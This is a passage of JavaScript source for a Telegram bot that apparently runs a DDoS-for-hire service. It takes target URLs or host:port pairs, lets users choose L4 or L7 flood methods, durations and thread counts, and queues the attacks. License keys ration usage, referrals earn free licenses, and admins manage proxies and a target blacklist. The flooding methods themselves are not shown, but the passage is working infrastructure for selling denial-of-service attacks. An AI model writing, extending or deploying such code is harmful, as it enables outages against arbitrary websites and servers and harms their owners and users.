bot.onText(/^\/active/, (msg) => {
    const chatId = msg.chat.id, userId = msg.from.id;
    const list = [...activeAttacks.values()].filter(a => a.userId === userId);
    if (!list.length) return bot.sendMessage(chatId, '📭 No active attacks.');
    const kb = { inline_keyboard: [] };
    let txt = '📊 *Your Active Attacks*\n\n';
    for (const a of list) {
        const rem = Math.max(0, Math.floor((a.endTime - now()) / 1000));
        const M = METHODS[a.methodKey];
        txt += `#${a.id} ${M.layer}·${M.label} → \`${a.target}\` — ${rem}s\n`;
        kb.inline_keyboard.push([{ text: `🛑 Stop #${a.id}`, callback_data: `stop_${a.id}` }]);
    }
    bot.sendMessage(chatId, txt, { parse_mode: 'Markdown', reply_markup: kb });
});

bot.onText(/^\/cancel/, (msg) => {
    userState.delete(msg.chat.id);
    bot.sendMessage(msg.chat.id, '❌ Cancelled.');
});

bot.onText(/^\/cancelqueue/, (msg) => {
    const chatId = msg.chat.id, userId = msg.from.id;
    const before = attackQueue.length;
    removeFromQueueByUser(userId);
    const removed = before - attackQueue.length;
    bot.sendMessage(chatId, removed > 0 ? `🛑 Cancelled ${removed} queued.` : '📭 Nothing queued.');
});

bot.onText(/^\/attack(?:\s+(.+))?/, (msg, match) => {
    const chatId = msg.chat.id, userId = msg.from.id;
    if (!isLicensed(userId)) return bot.sendMessage(chatId, '❌ No active license.');
    const lic = getLicenseForUser(userId);
    const raw = (match[1] || '').trim();

    (async () => {
        const join = await checkMembership(userId);
        if (!join.ok) return sendJoinPrompt(chatId, join.missing);

        if (!raw) {
            userState.set(chatId, { step: 'attack_target', data: {} });
            return bot.sendMessage(chatId, `🎯 *New Attack*\n\nSend *target*:`, { parse_mode: 'Markdown' });
        }

        const parts = raw.split(/\s+/);
        const target = parts[0];
        const methodKey = parts[1];
        if (!methodKey || !METHODS[methodKey]) {
            return bot.sendMessage(chatId,
                `❌ Format: \`/attack <target> <method> [dur] [threads]\`\n\nMethods: \`${Object.keys(METHODS).join(', ')}\``,
                { parse_mode: 'Markdown' });
        }
        const M = METHODS[methodKey];
        const dur = Math.min(parseInt(parts[2]) || 60, licMaxAttackDuration(lic));
        const thr = Math.min(parseInt(parts[3]) || 20, licMaxThreads(lic));

        let host = target, port = null;
        if (M.layer === 'L4') {
            const m = target.match(/^([^:]+):(\d+)$/);
            if (!m) return bot.sendMessage(chatId, '❌ L4 needs host:port.');
            host = m[1]; port = parseInt(m[2]);
        } else if (M.layer === 'L7') {
            if (!/^https?:\/\//i.test(host)) host = 'https://' + host;
        }
        dispatchAttack(chatId, userId, methodKey, host, port, dur, thr,
            t => bot.sendMessage(chatId, t, { parse_mode: 'Markdown' }));
    })();
});

// ─── DOCUMENT (proxy upload) ───
bot.on('document', async (msg) => {
    const chatId = msg.chat.id, userId = msg.from.id;
    const st = userState.get(chatId);
    if (!st || st.step !== 'adm_proxies')
        return bot.sendMessage(chatId, '📎 Open *Admin Panel → Add/Replace Proxies* first, then send .txt.', { parse_mode: 'Markdown' });
    if (!isAdmin(userId)) return bot.sendMessage(chatId, '⛔ Access denied.');
    const doc = msg.document;
    const name = (doc.file_name || '').toLowerCase();
    if (!name.endsWith('.txt')) return bot.sendMessage(chatId, '❌ .txt only.');
    if (doc.file_size && doc.file_size > 5 * 1024 * 1024) return bot.sendMessage(chatId, '❌ Max 5 MB.');

    let downloadedPath = null;
    try {
        downloadedPath = await bot.downloadFile(doc.file_id, CONFIG.TMP_DIR);
        const raw = fs.readFileSync(downloadedPath, 'utf8');
        const lines = parseProxyLines(raw);
        try { fs.unlinkSync(downloadedPath); } catch {}
        if (!lines.length) { userState.delete(chatId); return bot.sendMessage(chatId, '❌ No valid proxies.'); }
        const result = mergeProxies(lines, st.data.mode || 'add');
        userState.delete(chatId);
        return bot.sendMessage(chatId,
            `✅ *Proxies updated*\n📥 ${result.submitted} | ➕ ${result.added} | 🎯 total *${result.total}*`,
            { parse_mode: 'Markdown', reply_markup: adminMenuKeyboard() });
    } catch (err) {
        try { if (downloadedPath && fs.existsSync(downloadedPath)) fs.unlinkSync(downloadedPath); } catch {}
        userState.delete(chatId);
        return bot.sendMessage(chatId, `❌ ${esc(err.message)}`);
    }
});

// ─── MESSAGE HANDLER ───
bot.on('message', async (msg) => {
    if (!msg.text || msg.text.startsWith('/')) return;
    const chatId = msg.chat.id, userId = msg.from.id;
    const st = userState.get(chatId);
    if (!st) return;

    if (st.step === 'await_license') {
        const code = msg.text.trim().toUpperCase();
        const lic = licenses[code];
        if (!lic) return bot.sendMessage(chatId, '❌ Invalid license.');
        if (lic.expiresAt && lic.expiresAt < now()) return bot.sendMessage(chatId, '❌ Expired.');
        if ((lic.usedCount || 0) >= lic.maxUses) return bot.sendMessage(chatId, '❌ Fully used.');
        const join = await checkMembership(userId);
        if (!join.ok) return sendJoinPrompt(chatId, join.missing);

        lic.usedCount = (lic.usedCount || 0) + 1;
        lic.usedBy = lic.usedBy || []; lic.usedBy.push({ userId, at: now() });
        saveJSON(FILES.licenses, licenses);

        const u = getUser(userId);
        const startFrom = Math.max(now(), u.expiresAt || 0);
        u.licenseKey = code; u.activatedAt = now();
        u.expiresAt = startFrom + lic.durationDays * DAY;
        u.daily = { date: todayStr(), count: 0 }; u.lastAttackAt = 0;
        saveJSON(FILES.users, users);
        userState.delete(chatId);
        await bot.sendMessage(chatId,
            `✅ *Activated!*\n\n📅 ${lic.durationDays}d\n📊 ${lic.dailyLimit ?? 5}/day\n` +
            `⏳ ${lic.cooldownSeconds ?? 60}s | 🧵 ${lic.maxConcurrent ?? 1}\n` +
            `⏱ ${licMaxAttackDuration(lic)}s | ⚡ ${licMaxThreads(lic)}t`,
            { parse_mode: 'Markdown' });
        return bot.sendMessage(chatId, 'Menu:', { reply_markup: mainMenuKeyboard(userId) });
    }

    if (st.step === 'attack_target') {
        const t = msg.text.trim();
        const blocked = isBlacklisted(t);
        if (blocked) {
            userState.delete(chatId);
            return bot.sendMessage(chatId, `⛔ *Target blocked* — matches \`${esc(blocked)}\``, { parse_mode: 'Markdown' });
        }
        st.data.target = t;
        st.step = 'attack_layer';
        return bot.sendMessage(chatId,
            `🎯 Target: \`${esc(t)}\`\n\n*Select layer:*`,
            { parse_mode: 'Markdown', reply_markup: layerKeyboard() });
    }

    if (st.step === 'attack_port') {
        const p = parseInt(msg.text.trim());
        if (!p || p < 1 || p > 65535) return bot.sendMessage(chatId, '❌ Port 1-65535.');
        st.data.port = p;
        st.step = 'attack_duration';
        const lic = getLicenseForUser(userId);
        return bot.sendMessage(chatId, `⏱ Duration (1-${licMaxAttackDuration(lic)}s):`);
    }

    if (st.step === 'attack_duration') {
        const lic = getLicenseForUser(userId);
        const maxDur = licMaxAttackDuration(lic);
        const d = parseInt(msg.text.trim());
        if (!d || d < 1 || d > maxDur) return bot.sendMessage(chatId, `❌ 1-${maxDur}.`);
        st.data.duration = d;
        st.step = 'attack_threads';
        const maxThr = licMaxThreads(lic);
        return bot.sendMessage(chatId, `🧵 Threads (1-${maxThr}):`,
            { reply_markup: { inline_keyboard: [[{ text: `Default (${Math.min(20, maxThr)})`, callback_data: 'def_threads' }]] } });
    }

    if (st.step === 'attack_threads') {
        const lic = getLicenseForUser(userId);
        const maxThr = licMaxThreads(lic);
        const t = parseInt(msg.text.trim());
        if (!t || t < 1 || t > maxThr) return bot.sendMessage(chatId, `❌ 1-${maxThr}.`);
        st.data.threads = t;
        st.step = 'attack_confirm';
        const M = METHODS[st.data.methodKey];
        return bot.sendMessage(chatId,
            `🔧 *Confirm Attack*\n\nLayer: *${M.layer}* · ${M.label}\n` +
            `🎯 \`${st.data.target}\`${st.data.port ? `:${st.data.port}` : ''}\n` +
            `⏱ ${st.data.duration}s | 🧵 ${st.data.threads}t\n\nStart?`,
            { parse_mode: 'Markdown', reply_markup: attackConfirmKeyboard() });
    }

    if (st.step === 'bl_add') {
        if (!isAdmin(userId)) return;
        const raw = msg.text.trim().toLowerCase();
        if (!raw || raw.length > 200) return bot.sendMessage(chatId, '❌ Invalid pattern.');
        if (blacklist.map(b => String(b).toLowerCase()).includes(raw)) {
            userState.delete(chatId);
            return bot.sendMessage(chatId, '⚠️ Already blacklisted.', { reply_markup: adminMenuKeyboard() });
        }
        blacklist.push(raw); saveJSON(FILES.blacklist, blacklist);
        userState.delete(chatId);
        return bot.sendMessage(chatId, `✅ Added to blacklist: \`${esc(raw)}\`\n\n📋 Total: ${blacklist.length}`,
            { parse_mode: 'Markdown', reply_markup: adminMenuKeyboard() });
    }

    if (st.step === 'adm_lic_days') {
        if (!isAdmin(userId)) return;
        const d = parseInt(msg.text.trim());
        if (!d || d < 1 || d > 3650) return bot.sendMessage(chatId, '❌ 1-3650.');
        st.data.days = d; st.step = 'adm_lic_uses';
        return bot.sendMessage(chatId, '👥 Max activations:',
            { reply_markup: { inline_keyboard: [
                [{ text: '1', callback_data: 'lic_uses_1' }, { text: '5', callback_data: 'lic_uses_5' }],
                [{ text: '10', callback_data: 'lic_uses_10' }, { text: '∞', callback_data: 'lic_uses_inf' }],
            ] } });
    }

    if (st.step === 'adm_lic_daily') {
        if (!isAdmin(userId)) return;
        const d = parseInt(msg.text.trim());
        if (!d || d < 1 || d > 1000) return bot.sendMessage(chatId, '❌ 1-1000.');
        st.data.dailyLimit = d; st.step = 'adm_lic_cooldown';
        return bot.sendMessage(chatId, '⏳ Cooldown (seconds, 0-86400):');
    }

    if (st.step === 'adm_lic_cooldown') {
        if (!isAdmin(userId)) return;
        const s = parseInt(msg.text.trim());
        if (isNaN(s) || s < 0 || s > 86400) return bot.sendMessage(chatId, '❌ 0-86400.');
        st.data.cooldownSeconds = s; st.step = 'adm_lic_concurrent';
        return bot.sendMessage(chatId, '🧵 Concurrent (1-10):');
    }

    if (st.step === 'adm_lic_concurrent') {
        if (!isAdmin(userId)) return;
        const c = parseInt(msg.text.trim());
        if (!c || c < 1 || c > 10) return bot.sendMessage(chatId, '❌ 1-10.');
        st.data.maxConcurrent = c; st.step = 'adm_lic_atkdur';
        return bot.sendMessage(chatId, `⏱ Max attack duration (1-${CONFIG.MAX_ATTACK_DURATION}):`,
            { reply_markup: tierKeyboard('atkdur') });
    }

    if (st.step === 'adm_lic_atkdur') {
        if (!isAdmin(userId)) return;
        const d = parseInt(msg.text.trim());
        if (!d || d < 1 || d > CONFIG.MAX_ATTACK_DURATION) return bot.sendMessage(chatId, `❌ 1-${CONFIG.MAX_ATTACK_DURATION}.`);
        st.data.maxAttackDuration = d; st.step = 'adm_lic_threads';
        return bot.sendMessage(chatId, `⚡ Max threads (1-${CONFIG.HARD_MAX_THREADS}):`, { reply_markup: tierKeyboard('threads') });
    }

    if (st.step === 'adm_lic_threads') {
        if (!isAdmin(userId)) return;
        const t = parseInt(msg.text.trim());
        if (!t || t < 1 || t > CONFIG.HARD_MAX_THREADS) return bot.sendMessage(chatId, `❌ 1-${CONFIG.HARD_MAX_THREADS}.`);
        st.data.maxThreads = t; st.step = 'adm_lic_rate';
        return bot.sendMessage(chatId, `🚀 Max rate (1-${CONFIG.HARD_MAX_RATE}):`, { reply_markup: tierKeyboard('rate') });
    }

    if (st.step === 'adm_lic_rate') {
        if (!isAdmin(userId)) return;
        const r = parseInt(msg.text.trim());
        if (!r || r < 1 || r > CONFIG.HARD_MAX_RATE) return bot.sendMessage(chatId, `❌ 1-${CONFIG.HARD_MAX_RATE}.`);
        const key = genLicenseKey();
        licenses[key] = {
            key, durationDays: st.data.days, maxUses: st.data.uses,
            dailyLimit: st.data.dailyLimit, cooldownSeconds: st.data.cooldownSeconds,
            maxConcurrent: st.data.maxConcurrent, maxAttackDuration: st.data.maxAttackDuration,
            maxThreads: st.data.maxThreads, maxRate: r,
            usedCount: 0, usedBy: [], createdAt: now(),
            expiresAt: now() + 365 * DAY, createdBy: userId,
        };
        saveJSON(FILES.licenses, licenses);
        stats.totalLicenses = (stats.totalLicenses || 0) + 1;
        saveJSON(FILES.stats, stats);
        userState.delete(chatId);
        return bot.sendMessage(chatId,
            `✅ *License created*\n\n🔑 \`${key}\`\n\n📅 ${st.data.days}d | 👥 ${st.data.uses === 9999 ? '∞' : st.data.uses}\n` +
            `📊 ${st.data.dailyLimit}/day | ⏳ ${st.data.cooldownSeconds}s | 🧵 ${st.data.maxConcurrent}\n` +
            `⏱ ${st.data.maxAttackDuration}s | ⚡ ${st.data.maxThreads}t | 🚀 ${r}r`,
            { parse_mode: 'Markdown', reply_markup: adminMenuKeyboard() });
    }

    if (st.step === 'adm_broadcast') {
        if (!isAdmin(userId)) return;
        let ok = 0, fail = 0;
        for (const id of Object.keys(users)) {
            try { await bot.sendMessage(id, `📢 *${esc(CONFIG.BOT_NAME)} — Broadcast*\n\n${msg.text}`, { parse_mode: 'Markdown' }); ok++; }
            catch { fail++; }
        }
        userState.delete(chatId);
        return bot.sendMessage(chatId, `📢 ✅ ${ok} | ❌ ${fail}`);
    }

    if (st.step === 'adm_proxies') {
        if (!isAdmin(userId)) return;
        const lines = parseProxyLines(msg.text);
        if (!lines.length) return bot.sendMessage(chatId, '❌ No valid proxies. Format: `host:port`', { parse_mode: 'Markdown' });
        const result = mergeProxies(lines, st.data.mode || 'add');
        userState.delete(chatId);
        return bot.sendMessage(chatId,
            `✅ Proxies: submitted ${result.submitted}, added ${result.added}, total *${result.total}*`,
            { parse_mode: 'Markdown', reply_markup: adminMenuKeyboard() });
    }

    if (st.step === 'adm_ban' || st.step === 'adm_unban') {
        if (!isAdmin(userId)) return;
        const tgt = parseInt(msg.text.trim());
        if (!users[tgt]) return bot.sendMessage(chatId, '❌ Not found.');
        users[tgt].banned = st.step === 'adm_ban';
        saveJSON(FILES.users, users); userState.delete(chatId);
        return bot.sendMessage(chatId, `✅ \`${tgt}\` ${st.step === 'adm_ban' ? 'banned' : 'unbanned'}.`, { parse_mode: 'Markdown' });
    }

    if (st.step === 'adm_reset_cd') {
        if (!isAdmin(userId)) return;
        const tgt = parseInt(msg.text.trim());
        if (!users[tgt]) return bot.sendMessage(chatId, '❌ Not found.');
        users[tgt].lastAttackAt = 0;
        users[tgt].daily = { date: todayStr(), count: 0 };
        saveJSON(FILES.users, users); userState.delete(chatId);
        return bot.sendMessage(chatId, `♻️ Reset for \`${tgt}\`.`, { parse_mode: 'Markdown' });
    }

    if (st.step === 'adm_add_admin' || st.step === 'adm_rm_admin') {
        if (!isOwner(userId)) return bot.sendMessage(chatId, '❌ Owner only.');
        const tgt = parseInt(msg.text.trim());
        if (!tgt) return;
        if (st.step === 'adm_add_admin') { if (!admins.includes(tgt)) admins.push(tgt); }
        else { admins = admins.filter(a => a !== tgt); }
        saveJSON(FILES.admins, admins); userState.delete(chatId);
        return bot.sendMessage(chatId, `✅ Admin \`${tgt}\` ${st.step === 'adm_add_admin' ? 'added' : 'removed'}.`, { parse_mode: 'Markdown' });
    }

    if (st.step === 'adm_edit_license_key') {
        if (!isAdmin(userId)) return;
        const key = msg.text.trim().toUpperCase();
        if (!licenses[key]) { userState.delete(chatId); return bot.sendMessage(chatId, '❌ Not found.', { reply_markup: adminMenuKeyboard() }); }
        st.data.key = key; st.step = 'adm_edit_license_menu';
        return sendLicenseEditMenu(chatId, key);
    }

    if (st.step === 'adm_edit_value') {
        if (!isAdmin(userId)) return;
        const key = st.data.key, field = st.data.field;
        const lic = licenses[key];
        if (!lic) { userState.delete(chatId); return bot.sendMessage(chatId, '❌ Gone.'); }
        const val = parseInt(msg.text.trim());
        if (isNaN(val)) return bot.sendMessage(chatId, '❌ Number.');
        let ok = true, err = '';
        switch (field) {
            case 'days':       if (val < 1 || val > 3650) { ok = false; err = '1-3650'; } else lic.durationDays = val; break;
            case 'uses':       if (val < 1 || val > 99999) { ok = false; err = '1-99999'; } else lic.maxUses = val; break;
            case 'daily':      if (val < 1 || val > 1000) { ok = false; err = '1-1000'; } else lic.dailyLimit = val; break;
            case 'cooldown':   if (val < 0 || val > 86400) { ok = false; err = '0-86400'; } else lic.cooldownSeconds = val; break;
            case 'concurrent': if (val < 1 || val > 10) { ok = false; err = '1-10'; } else lic.maxConcurrent = val; break;
            case 'atkdur':     if (val < 1 || val > CONFIG.MAX_ATTACK_DURATION) { ok = false; err = `1-${CONFIG.MAX_ATTACK_DURATION}`; } else lic.maxAttackDuration = val; break;
            case 'threads':    if (val < 1 || val > CONFIG.HARD_MAX_THREADS) { ok = false; err = `1-${CONFIG.HARD_MAX_THREADS}`; } else lic.maxThreads = val; break;
            case 'rate':       if (val < 1 || val > CONFIG.HARD_MAX_RATE) { ok = false; err = `1-${CONFIG.HARD_MAX_RATE}`; } else lic.maxRate = val; break;
            default:           ok = false; err = 'unknown';
        }
        if (!ok) return bot.sendMessage(chatId, `❌ ${err}. Send again:`);
        saveJSON(FILES.licenses, licenses);
        st.step = 'adm_edit_license_menu';
        return sendLicenseEditMenu(chatId, key, `✅ ${field} → ${val}`);
    }
});

function sendLicenseEditMenu(chatId, key, header = '') {
    const lic = licenses[key];
    if (!lic) return bot.sendMessage(chatId, '❌ Not found.', { reply_markup: adminMenuKeyboard() });
    const txt = (header ? header + '\n\n' : '') +
        `✏️ *Editing License*\n\n🔑 \`${key}\`\n\n` +
        `📅 Days: ${lic.durationDays}\n👥 Uses: ${lic.usedCount}/${lic.maxUses === 9999 ? '∞' : lic.maxUses}\n` +
        `📊 Daily: ${lic.dailyLimit ?? 5}\n⏳ CD: ${lic.cooldownSeconds ?? 60}s\n🧵 Conc: ${lic.maxConcurrent ?? 1}\n` +
        `⏱ Dur: ${licMaxAttackDuration(lic)}s\n⚡ Threads: ${licMaxThreads(lic)}\n🚀 Rate: ${licMaxRate(lic)}\n\nPick a field:`;
    return bot.sendMessage(chatId, txt, { parse_mode: 'Markdown', reply_markup: editLicenseKeyboard(key) });
}

// ─── CALLBACK HANDLER ───
bot.on('callback_query', async (q) => {
    const chatId = q.message.chat.id, userId = q.from.id, msgId = q.message.message_id, data = q.data;
    const ans  = t => bot.answerCallbackQuery(q.id, { text: t }).catch(() => {});
    const edit = (t, kb) => bot.editMessageText(t, { chat_id: chatId, message_id: msgId, parse_mode: 'Markdown', reply_markup: kb }).catch(() => {});

    if (data === 'noop') return ans('');

    if (data === 'fj_verify') {
        const res = await checkMembership(userId);
        if (!res.ok) {
            return bot.answerCallbackQuery(q.id, { text: `❌ Still missing: ${res.missing.map(c => c.title || c.username).join(', ')}`, show_alert: true }).catch(() => {});
        }
        await bot.answerCallbackQuery(q.id, { text: '✅ Verified!' }).catch(() => {});
        await bot.deleteMessage(chatId, msgId).catch(() => {});
        return showMainPanel(chatId, userId, q.from.first_name);
    }

    if (data === 'ref_menu') {
        const uname = await getBotUsername();
        if (!uname) return ans('⚠️ Not ready');
        const ref = getReferral(userId);
        const link = `https://t.me/${uname}?start=ref_${userId}`;
        const count = ref.count || 0;
        const filled = Math.min(count, CONFIG.REFERRAL_TARGET);
        const bar = '█'.repeat(filled) + '░'.repeat(Math.max(0, CONFIG.REFERRAL_TARGET - filled));
        return edit(
            `🎁 *Invite & Earn*\n\n\`${link}\`\n\nProgress: ${bar} *${count}/${CONFIG.REFERRAL_TARGET}*\n\n` +
            `🎁 ${CONFIG.REFERRAL_TARGET} invites = FREE license`,
            mainMenuKeyboard(userId));
    }

    if (data === 'menu_attack') {
        if (!isLicensed(userId)) return ans('❌ No license');
        const join = await checkMembership(userId);
        if (!join.ok) { await sendJoinPrompt(chatId, join.missing); return ans('🔒 Join'); }
        userState.set(chatId, { step: 'attack_target', data: {} });
        const queueLock = Math.max(0, Math.ceil((queueLockedUntil - now()) / 1000));
        const activeNote = activeAttacks.size > 0
            ? `\n\n⚠️ *Note:* Attack active. Your attack will be queued (${CONFIG.QUEUE_GAP_MS/1000}s gap).`
            : (queueLock > 0 ? `\n\n⚠️ *Note:* Queue cooldown ${queueLock}s — your attack will be queued.` : '');
        return edit(`🎯 *New Attack*\n\n🔗 Send target URL:${activeNote}`, null);
    }

    if (data === 'menu_active') {
        const list = [...activeAttacks.values()].filter(a => a.userId === userId);
        if (!list.length) return ans('📭 None');
        const kb = { inline_keyboard: [] };
        let txt = '📊 *Active*\n\n';
        for (const a of list) {
            const rem = Math.max(0, Math.floor((a.endTime - now()) / 1000));
            const M = METHODS[a.methodKey];
            txt += `#${a.id} ${M.layer}·${M.label} \`${a.target}\` — ${rem}s\n`;
            kb.inline_keyboard.push([{ text: `🛑 Stop #${a.id}`, callback_data: `stop_${a.id}` }]);
        }
        return edit(txt, kb);
    }

    if (data === 'menu_queue') {
        const queueLock = Math.max(0, Math.ceil((queueLockedUntil - now()) / 1000));
        let txt = '📋 *Attack Queue*\n\n';
        if (activeAttacks.size > 0) {
            const a = [...activeAttacks.values()][0];
            const rem = Math.max(0, Math.ceil((a.endTime - now()) / 1000));
            const M = METHODS[a.methodKey];
            txt += `🔴 *Active:* #${a.id} → \`${a.target}\` (${rem}s)\n${M.layer}·${M.label}\n\n`;
        } else txt += `🟢 *Active:* none\n\n`;
        if (queueLock > 0) txt += `🔒 *Cooldown:* ${queueLock}s\n\n`;
        if (!attackQueue.length) txt += `📭 Queue empty`;
        else {
            txt += `⏳ *Queued:* ${attackQueue.length}\n\n`;
            attackQueue.slice(0, 15).forEach((qq, i) => {
                const mine = qq.userId === userId ? ' ⬅️' : '';
                const M = METHODS[qq.methodKey];
                txt += `${i + 1}. \`${qq.target}\` — ${qq.duration}s ${M.layer}·${M.label}${mine}\n`;
            });
            if (attackQueue.length > 15) txt += `... +${attackQueue.length - 15} more\n`;
        }
        return edit(txt, mainMenuKeyboard(userId));
    }

    if (data === 'menu_license') {
        const u = getUser(userId), lic = getLicenseForUser(userId);
        resetDailyIfNeeded(u);
        const cdRemain = Math.max(0, Math.ceil((u.lastAttackAt + (lic?.cooldownSeconds ?? 60)*1000 - now()) / 1000));
        return edit(
            `🔑 *License Info*\n\n🆔 \`${userId}\`\n📝 \`${u.licenseKey || '—'}\`\n` +
            `📅 ${fmtDate(u.activatedAt)} → ${fmtDate(u.expiresAt)}\n\n` +
            `📊 ${u.daily.count}/${lic?.dailyLimit ?? 5} | ⏳ ${lic?.cooldownSeconds ?? 60}s ${cdRemain > 0 ? `(${cdRemain}s)` : '✅'}\n` +
            `🧵 ${lic?.maxConcurrent ?? 1} | ⏱ ${licMaxAttackDuration(lic)}s | ⚡ ${licMaxThreads(lic)}t\n` +
            `🔥 Total: ${u.totalAttacks || 0}`,
            mainMenuKeyboard(userId));
    }

    if (data === 'menu_admin' && isAdmin(userId)) return edit('🛡 *Admin Panel*', adminMenuKeyboard());

    if (data.startsWith('layer_')) {
        const st = userState.get(chatId);
        if (!st || st.step !== 'attack_layer') return ans('Session expired');
        const layer = data.slice('layer_'.length);
        st.data.layer = layer; st.step = 'attack_method';
        const note = layer === 'L4' ? '\n\n_L4 attacks need a port — you\'ll send it after picking a method._' : '';
        return edit(`🎯 Target: \`${esc(st.data.target)}\`\n\n*Select ${layer} method:*${note}`, methodKeyboard(layer, 0));
    }

    if (data === 'back_layer') {
        const st = userState.get(chatId);
        if (!st || !st.data) return ans('Expired');
        st.step = 'attack_layer';
        return edit(`🎯 Target: \`${esc(st.data.target || '?')}\`\n\n*Select layer:*`, layerKeyboard());
    }

    if (data.startsWith('methpage_')) {
        const parts = data.split('_');
        const layer = parts[1], page = parseInt(parts[2]) || 0;
        return edit(`*Select ${layer} method:*\n_Page ${page + 1}_`, methodKeyboard(layer, page));
    }

    if (data.startsWith('meth_')) {
        const st = userState.get(chatId);
        if (!st || st.step !== 'attack_method') return ans('Session expired');
        const methodKey = data.slice('meth_'.length);
        if (!METHODS[methodKey]) return ans('Unknown method');
        st.data.methodKey = methodKey;
        const M = METHODS[methodKey];
        if (M.layer === 'L4') {
            st.step = 'attack_port';
            return edit(`🔧 Method: *${M.label}* (${M.layer})\n🎯 Target: \`${esc(st.data.target)}\`\n\nSend port (1-65535):`, null);
        }
        st.step = 'attack_duration';
        const lic = getLicenseForUser(userId);
        return edit(`🔧 Method: *${M.label}* (${M.layer})\n🎯 Target: \`${esc(st.data.target)}\`\n\n⏱ Duration (1-${licMaxAttackDuration(lic)}s):`, null);
    }

    if (data === 'def_threads') {
        const st = userState.get(chatId);
        if (!st) return ans('Expired');
        const lic = getLicenseForUser(userId);
        st.data.threads = Math.min(20, licMaxThreads(lic));
        st.step = 'attack_confirm';
        const M = METHODS[st.data.methodKey];
        return edit(
            `🔧 *Confirm Attack*\n\nLayer: *${M.layer}* · ${M.label}\n` +
            `🎯 \`${st.data.target}\`${st.data.port ? `:${st.data.port}` : ''}\n` +
            `⏱ ${st.data.duration}s | 🧵 ${st.data.threads}t\n\nStart?`,
            attackConfirmKeyboard());
    }

    if (data === 'atk_cancel') {
        userState.delete(chatId);
        return edit('❌ Cancelled.', mainMenuKeyboard(userId));
    }

    if (data === 'atk_confirm') {
        const st = userState.get(chatId);
        if (!st || st.step !== 'attack_confirm') return ans('Expired');
        const { target, methodKey, port, duration, threads } = st.data;
        const join = await checkMembership(userId);
        if (!join.ok) { await sendJoinPrompt(chatId, join.missing); return ans('🔒 Join'); }
        userState.delete(chatId);
        let host = target, p = port;
        if (METHODS[methodKey].layer === 'L7' && !/^https?:\/\//i.test(host)) host = 'https://' + host;
        dispatchAttack(chatId, userId, methodKey, host, p, duration, threads, t => edit(t));
        return ans('🚀');
    }

    if (data.startsWith('stop_')) {
        const id = parseInt(data.slice(5));
        const a = activeAttacks.get(id);
        if (!a) return ans('Not found');
        if (a.userId !== userId && !isAdmin(userId)) return ans('No perm');
        try { if (a.proc) a.proc.kill('SIGKILL'); } catch {}
        return ans(`🛑 Stopped #${id}`);
    }

    if (!isAdmin(userId)) return ans('No perm');

    if (data === 'bl_menu') {
        const kb = { inline_keyboard: [] };
        for (const b of blacklist.slice(0, 25)) {
            kb.inline_keyboard.push([{ text: `🗑 ${b}`, callback_data: `bl_rm_${Buffer.from(b).toString('hex')}` }]);
        }
        kb.inline_keyboard.push([{ text: '➕ Add Pattern', callback_data: 'bl_add' }]);
        kb.inline_keyboard.push([{ text: '↩️ Back', callback_data: 'menu_admin' }]);
        return edit(`⛔ *Blacklist*\n\nCount: *${blacklist.length}*\n\n` +
            (blacklist.length ? blacklist.slice(0, 25).map(b => `• \`${esc(b)}\``).join('\n') + (blacklist.length > 25 ? `\n... +${blacklist.length - 25}` : '') : `No patterns.`) +
            `\n\n*Formats:* \`example.com\`, \`.ir\`, \`*.gov\``, kb);
    }

    if (data === 'bl_add') { userState.set(chatId, { step: 'bl_add', data: {} }); return edit(`➕ *Add Blacklist Pattern*\n\nSend pattern:`, null); }

    if (data.startsWith('bl_rm_')) {
        const hex = data.slice('bl_rm_'.length);
        try {
            const pat = Buffer.from(hex, 'hex').toString();
            const before = blacklist.length;
            blacklist = blacklist.filter(b => b !== pat);
            saveJSON(FILES.blacklist, blacklist);
            return ans(`🗑 Removed (${before - blacklist.length})`);
        } catch { return ans('Invalid'); }
    }

    if (data === 'adm_stats') {
        return edit(
            `📊 *${esc(CONFIG.BOT_NAME)} — Stats*\n\n👥 Users: ${Object.keys(users).length}\n🔑 Licenses: ${Object.keys(licenses).length}\n` +
            `⛔ Blacklist: ${blacklist.length}\n🎁 Referrals: ${Object.keys(referrals).length}\n` +
            `⚡ Active: ${activeAttacks.size}/${CONFIG.MAX_CONCURRENT_ATTACKS}\n⏳ Queue: ${attackQueue.length}/${CONFIG.MAX_QUEUE_SIZE}\n` +
            `🔒 Queue cooldown: ${Math.max(0, Math.ceil((queueLockedUntil - now()) / 1000))}s\n⏱ Gap: ${CONFIG.QUEUE_GAP_MS/1000}s\n` +
            `🔥 Total: ${stats.totalAttacks}\n💾 RAM: ${Math.round(process.memoryUsage().rss / 1048576)}MB / free ${freeMemMB()}MB\n` +
            `⏱ Uptime: ${Math.floor(process.uptime() / 60)}m`,
            adminMenuKeyboard());
    }

    if (data === 'adm_pool') {
        let txt = `🏊 *Pool Status*\n\nActive: ${activeAttacks.size}/${CONFIG.MAX_CONCURRENT_ATTACKS}\nQueue: ${attackQueue.length}/${CONFIG.MAX_QUEUE_SIZE}\n` +
            `Queue cooldown: ${Math.max(0, Math.ceil((queueLockedUntil - now()) / 1000))}s\nGap: ${CONFIG.QUEUE_GAP_MS/1000}s\nFree RAM: ${freeMemMB()}MB\n\n`;
        if (activeAttacks.size > 0) {
            const a = [...activeAttacks.values()][0];
            const rem = Math.max(0, Math.ceil((a.endTime - now()) / 1000));
            const M = METHODS[a.methodKey];
            txt += `🔴 #${a.id} ${M.layer}·${M.label} \`${a.target}\` (${rem}s)\n`;
        }
        return edit(txt, adminMenuKeyboard());
    }

    if (data === 'adm_queue') {
        let txt = '📋 *Full Queue*\n\n';
        if (!attackQueue.length) txt += 'Empty.';
        else {
            txt += `Total: ${attackQueue.length}/${CONFIG.MAX_QUEUE_SIZE}\n\n`;
            attackQueue.slice(0, 30).forEach((q, i) => {
                const u = getUser(q.userId);
                const M = METHODS[q.methodKey];
                txt += `${i + 1}. \`${q.target}\` — ${q.duration}s ${M.layer}·${M.label} — ${esc(u.username || u.firstName || q.userId)}\n`;
            });
            if (attackQueue.length > 30) txt += `... +${attackQueue.length - 30} more\n`;
        }
        return edit(txt, adminMenuKeyboard());
    }

    if (data === 'adm_users') {
        const ids = Object.keys(users);
        if (!ids.length) return edit('No users.', adminMenuKeyboard());
        let txt = '👥 *Users (last 25)*\n\n';
        ids.slice(-25).forEach(id => {
            const u = users[id];
            const st = u.banned ? '🚫' : (isLicensed(id) ? '✅' : '❌');
            resetDailyIfNeeded(u);
            txt += `${st} \`${id}\` ${u.username ? '@' + esc(u.username) : esc(u.firstName || '')} — ${u.daily?.count ?? 0}\n`;
        });
        return edit(txt, adminMenuKeyboard());
    }

